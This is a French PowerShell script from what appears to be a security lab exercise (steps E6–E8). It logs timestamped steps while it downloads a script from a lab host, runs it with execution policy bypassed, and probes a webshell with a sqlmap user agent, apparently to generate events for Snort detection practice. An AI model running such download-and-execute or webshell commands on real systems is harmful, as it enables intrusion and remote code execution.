# Activite 4 - Etapes E6, E7, E8 (console PowerShell non-admin dans C:\TP\ressources)
Set-Location C:\TP\ressources
$log = "C:\TP\out\journal_de_bord.txt"

function Log-Step($step, $note) {
    $now = Get-Date
    $line = "{0} | Local: {1} | UTC: {2} | {3}" -f $step, $now.ToString("yyyy-MM-dd HH:mm:ss zzz"), $now.ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ss.fffZ"), $note
    Write-Host $line
    Add-Content -Path $log -Value $line -Encoding UTF8
}

# E6 - Telechargement d'un outil (maj.ps1)
Log-Step "E6_START" "Invoke-WebRequest http://192.168.56.10:8080/maj.ps1"
Invoke-WebRequest -Uri "http://192.168.56.10:8080/maj.ps1" -OutFile "$env:USERPROFILE\Downloads\maj.ps1" -UseBasicParsing
Log-Step "E6_END" "maj.ps1 telecharge (HTTP 200) dans Downloads"
Start-Sleep -Seconds 3

# E7 - Execution de maj.ps1
Log-Step "E7_START" "powershell -ExecutionPolicy Bypass -File Downloads\maj.ps1"
powershell -ExecutionPolicy Bypass -File "$env:USERPROFILE\Downloads\maj.ps1"
Log-Step "E7_END" "maj.ps1 execute (C:\Users\Public\maj_ci3.txt + DNS c2.ci3-lab.example)"
Start-Sleep -Seconds 3

# E8 - Test d'un webshell avec User-Agent sqlmap/1.8 (404 attendu)
Log-Step "E8_START" "Invoke-WebRequest shell.php?cmd=whoami (User-Agent sqlmap/1.8)"
try {
    Invoke-WebRequest -Uri "http://192.168.56.10:8080/shell.php?cmd=whoami" -UserAgent "sqlmap/1.8" -UseBasicParsing | Out-Null
    Log-Step "E8_END" "HTTP 200 inattendu"
} catch {
    Write-Host "E8 HTTP error (404 attendu): $($_.Exception.Message)"
    Log-Step "E8_END" "HTTP 404 attendu (requete journalisee par web-tp et Snort R4+R6)"
}
Write-Host "ACT4_PART2_DONE"
